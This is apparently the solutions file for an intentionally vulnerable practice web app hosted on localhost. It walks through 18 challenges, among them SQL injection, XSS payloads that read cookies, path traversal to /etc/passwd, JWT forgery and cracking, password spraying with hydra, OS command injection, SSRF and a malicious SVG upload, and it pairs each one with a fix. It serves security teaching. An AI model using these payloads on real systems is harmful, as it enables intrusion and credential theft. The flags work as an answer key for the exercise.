# Solutions (spoilers!)

Target: `http://127.0.0.1:8080`. Each solution includes how to fix the bug, which is what interviewers usually ask next.

---

## #1: Recon via robots.txt
```bash
curl http://127.0.0.1:8080/robots.txt
curl http://127.0.0.1:8080/backup/notes.txt
# or: ffuf -u http://127.0.0.1:8080/FUZZ -w /usr/share/wordlists/dirb/common.txt
```
Flag: `NEON{r0b0ts_t3ll_s3cr3ts}`
**Fix:** robots.txt is not access control. Never deploy backups or notes to the web root, and block them at the server.

## #2: Default credentials
The page source of `/login` contains `<!-- dev note: test account guest/guest ... -->`. Log in as `guest / guest`; the flag is in the dashboard's private note.
Flag: `NEON{d3fault_cr3ds_ftw}`
**Fix:** remove test accounts before release, strip comments from templates, enforce a password policy.

## #3: SQL injection login bypass
Username: `admin' --`, any password. The query becomes:
```sql
SELECT * FROM users WHERE username = 'admin' --' AND password = '...'
```
`' OR 1=1 --` also works (it logs you in as the first user). Automated: `sqlmap -u http://127.0.0.1:8080/login --data "username=a&password=b" -p username --level 2`
Flag: `NEON{sql_1nj3ct10n_byp4ss}`
**Fix:** parameterized queries (`WHERE username = ? AND password = ?`), hashed passwords (bcrypt/argon2), no raw SQL errors shown to users.

## #4: Reflected XSS
```
http://127.0.0.1:8080/search?q=<script>alert(1)</script>
http://127.0.0.1:8080/search?q=<img src=x onerror=alert(1)>
```
Flag: `NEON{r3fl3ct3d_n30n_xss}` (pops up at the bottom after the alert)
**Fix:** HTML-escape output (`<%= %>` not `<%- %>` in EJS), add a Content-Security-Policy.

## #5: Stored XSS
Post a comment on any blog post: `<img src=x onerror=alert(document.cookie)>`. Reload the post. Note that the session cookie is readable (no `HttpOnly`), so a real attacker could steal sessions.
Flag: `NEON{st0r3d_xss_gr4ff1t1}`
**Fix:** escape on output, sanitize rich text (DOMPurify), set `HttpOnly` on session cookies, use CSP.

## #6: IDOR
Logged in as any user, visit `/profile?id=1`.
Flag: `NEON{1d0r_r00t_d14ry}` (the admin's private note, which also hints at flag #8)
**Fix:** server-side authorization check: users may only read their own record unless they are admin.

## #7: Path traversal
```bash
curl "http://127.0.0.1:8080/download?file=../flag_traversal.txt"
curl "http://127.0.0.1:8080/download?file=../../../../etc/passwd"   # when running on Linux
```
Flag: `NEON{d0t_d0t_sl4sh_w1n}`
**Fix:** use `path.basename()`, or an allow-list of file IDs, and verify the resolved path stays inside the folder.

## #8: Forged JWT
1. Log in as anyone. Copy the `session` cookie (DevTools → Application → Cookies, or the dashboard shows it).
2. Find the secret: it's in `/.env` (`JWT_SECRET=secret`), or crack it:
   ```bash
   echo '<token>' > jwt.txt
   hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
   # or: john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256
   ```
3. Forge an admin token:
   ```bash
   python3 -c "
   import hmac,hashlib,base64,json
   b=lambda d: base64.urlsafe_b64encode(d).rstrip(b'=').decode()
   h=b(json.dumps({'alg':'HS256','typ':'JWT'}).encode()); p=b(json.dumps({'sub':2,'username':'guest','role':'admin'}).encode())
   s=b(hmac.new(b'secret',f'{h}.{p}'.encode(),hashlib.sha256).digest()); print(f'{h}.{p}.{s}')"
   ```
   Or use jwt_tool: `jwt_tool <token> -T -S hs256 -p secret`.
4. Replace the cookie and open `/admin`.

Flag: `NEON{jwt_f0rg3d_r00t_4cc3ss}`
**Fix:** a long random secret kept out of the web root; never trust authorization claims blindly, so load the role from the DB.

## #9: Username enumeration + password spraying
- `/login` says "no such operative" vs "wrong passphrase", and `/register` says "already exists".
- The "Meet the team" post leaks `k.tanaka` and says he "loves bright days, sunlight". That's a hint at the password.
```bash
hydra -l k.tanaka -P wordlists/passwords.txt 127.0.0.1 -s 8080 \
  http-post-form "/login:username=^USER^&password=^PASS^:F=ACCESS DENIED"
```
Password: `sunshine`. The flag is in his dashboard note.
Flag: `NEON{us3r_3num_and_spr4y}`
**Fix:** one generic error message, rate limiting, account lockout, MFA, and a ban on common passwords.

## #10: Exposed .env
```bash
curl http://127.0.0.1:8080/.env
```
Flag: `NEON{d0tenv_3xp0s3d}`. It also leaks `JWT_SECRET=secret` (see #8).
**Fix:** keep config outside the public folder, never serve dotfiles, and use a secrets manager.

---

# HARD MODE solutions

Start it with `npm run hard`. Separate scoreboard (`data/neon-hard.db`). Target `http://127.0.0.1:8080`.

## #11 Recon — hidden API (forced browsing)
No robots.txt/.env to help. Fuzz:
```bash
ffuf -u http://127.0.0.1:8080/FUZZ -w wordlists/paths.txt -mc 200
curl http://127.0.0.1:8080/api/v2/debug
```
Flag: `NEON{fuzz_th3_h1dd3n_4p1}`
**Fix:** don't ship debug endpoints to prod; authenticate internal APIs; don't rely on obscurity.

## #12 Blind SQL injection (boolean-based)
`/api/lookup?handle=` returns only `{"exists":true|false}`.
```bash
# true vs false:
curl "http://127.0.0.1:8080/api/lookup?handle=x' OR '1'='1"      # exists:true
curl "http://127.0.0.1:8080/api/lookup?handle=x' AND '1'='2"     # exists:false
# dump the users table (one hidden account, svc.metrics, holds the flag in its note):
sqlmap -u "http://127.0.0.1:8080/api/lookup?handle=x" -p handle --technique=B --dump -T users
```
The hidden `svc.metrics` account's private_note holds the flag: `NEON{bl1nd_but_n0t_s4f3}`
(Manual: `handle=svc.metrics' AND substr(private_note,1,1)='m' -- ` then walk each char.)
**Fix:** parameterized queries; identical responses regardless of row existence.

## #13 OS command injection
`/tools` runs `ping`. Inject a second command:
```bash
# Linux:
curl "http://127.0.0.1:8080/tools/net?host=127.0.0.1;%20cat%20cmdi_flag.txt"
# Windows host:
curl "http://127.0.0.1:8080/tools/net?host=127.0.0.1%20&%20type%20cmdi_flag.txt"
```
Flag: `NEON{rc3_v14_c0mm4nd_1nj}`
**Fix:** never pass user input to a shell; use `execFile`/spawn with an argument array and validate the host.

## #14 SSRF
`/import?url=` makes the server fetch any URL, including internal ones:
```bash
curl "http://127.0.0.1:8080/api/import?url=http://127.0.0.1:9099/metrics"
```
Flag: `NEON{ssrf_t0_1nt3rn4l_s3rv1c3}`
**Fix:** allow-list destinations, resolve+block private/loopback ranges, drop redirects, no raw response passthrough.

## #15 Mass assignment
Registration copies a `role` field straight from the body:
```bash
curl -c j.txt --data "username=pwned&password=x&role=admin" http://127.0.0.1:8080/register
curl -b j.txt http://127.0.0.1:8080/admin
```
Flag: `NEON{m4ss_4ss1gn_t0_4dm1n}`
**Fix:** never bind request fields wholesale; explicitly set `role='user'`; use an allow-list of writable fields.

## #16 JWT crack (no leaked secret)
```bash
# grab your session cookie, save the JWT to token.txt, then:
hashcat -m 16500 token.txt /usr/share/wordlists/rockyou.txt
# -> secret = butterfly. Forge an admin token:
jwt_tool <token> -T -S hs256 -p butterfly     # set role=admin
```
Visit `/admin` with the forged cookie. Flag: `NEON{cr4ck3d_th3_jwt_s3cr3t}`
**Fix:** long random secret from a secrets manager; load role from the DB, never from the token.

## #17 XSS filter bypass
`<script>` is stripped. Use an event handler:
```
http://127.0.0.1:8080/search?q=<svg onload=alert(1)>
http://127.0.0.1:8080/search?q=<img src=x onerror=alert(1)>
```
Flag: `NEON{f1lt3r_byp4ss3d_svg}`
**Fix:** allow-list/encode on output, don't blocklist tags; add CSP.

## #18 Malicious file upload (stored XSS)
Upload an SVG containing script, then open it directly:
```bash
printf '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)"></svg>' > pwn.svg
curl -F "file=@pwn.svg;type=image/svg+xml" http://127.0.0.1:8080/upload
# open the returned /uploads/... URL in a browser
```
Flag: `NEON{up10ad3d_svg_pwn3d}`
**Fix:** validate content (not just extension), strip SVG scripts, serve uploads from a separate origin with `Content-Disposition: attachment` and a restrictive CSP.
